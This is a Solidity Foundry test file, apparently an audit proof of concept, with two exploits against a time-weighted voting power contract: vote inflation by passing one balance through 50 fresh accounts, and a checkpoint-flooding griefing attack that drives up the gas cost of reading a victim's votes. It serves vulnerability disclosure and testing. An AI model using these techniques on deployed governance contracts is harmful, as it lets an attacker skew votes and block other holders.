// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test, console} from "forge-std/Test.sol";
import {TimeWeightedVotingPower} from "../../src/implementation/TimeWeightedVotingPower.sol";
import {IVotesCheckpoints} from "../../src/interfaces/IVotesCheckpoints.sol";
import {ICycleModule} from "../../src/interfaces/ICycleModule.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {ERC20Votes} from "@openzeppelin/contracts/token/ERC20/extensions/ERC20Votes.sol";
import {EIP712} from "@openzeppelin/contracts/utils/cryptography/EIP712.sol";
import {CycleModule} from "../../src/implementation/CycleModule.sol";
import {AbstractCycleModule} from "../../src/abstract/AbstractCycleModule.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";

contract Tok is ERC20, ERC20Votes {
    constructor() ERC20("T", "T") EIP712("T", "1") {}

    function mint(address a, uint256 x) external {
        if (delegates(a) == address(0)) _delegate(a, a);
        _mint(a, x);
    }

    function transfer(address to, uint256 x) public override returns (bool) {
        if (delegates(to) == address(0)) _delegate(to, to);
        return super.transfer(to, x);
    }

    function _update(address f, address t, uint256 v) internal override(ERC20, ERC20Votes) {
        super._update(f, t, v);
    }
}

contract PoC is Test {
    Tok tok;
    CycleModule cm;
    TimeWeightedVotingPower s;

    function setUp() public {
        vm.roll(10);
        tok = new Tok();
        cm = CycleModule(
            address(
                new ERC1967Proxy(
                    address(new CycleModule()),
                    abi.encodeWithSelector(AbstractCycleModule.initialize.selector, 1000, address(this))
                )
            )
        );
        s = new TimeWeightedVotingPower(IVotesCheckpoints(address(tok)), ICycleModule(address(cm)));
    }

    // attacker holds X from before cycle start; ping-pongs through k fresh accounts
    function test_pingpong() public {
        address a0 = address(0x1000);
        vm.roll(5); // before cycle start (start=10)
        tok.mint(a0, 100e18);
        vm.roll(11);
        uint256 total;
        address cur = a0;
        for (uint256 i = 1; i <= 50; i++) {
            total += s.getCurrentVotingPower(cur); // "vote"
            address nxt = address(uint160(0x1000 + i));
            vm.prank(cur);
            tok.transfer(nxt, 100e18);
            vm.roll(block.number + 1);
            cur = nxt;
        }
        vm.roll(10 + 1000);
        total += s.getCurrentVotingPower(cur);
        console.log("balance 100e18, summed vote power:", total / 1e18);
    }

    function test_checkpointGrief() public {
        address victim = address(0xBEEF);
        tok.mint(victim, 100e18);
        address g = address(0x6666);
        tok.mint(g, 1e18);
        vm.roll(11);
        for (uint256 i; i < 900; i++) {
            vm.prank(g);
            tok.transfer(victim, 1);
            vm.roll(block.number + 1);
        }
        uint256 g0 = gasleft();
        s.getCurrentVotingPower(victim);
        console.log("gas for 900 ckpts:", g0 - gasleft());
    }
}
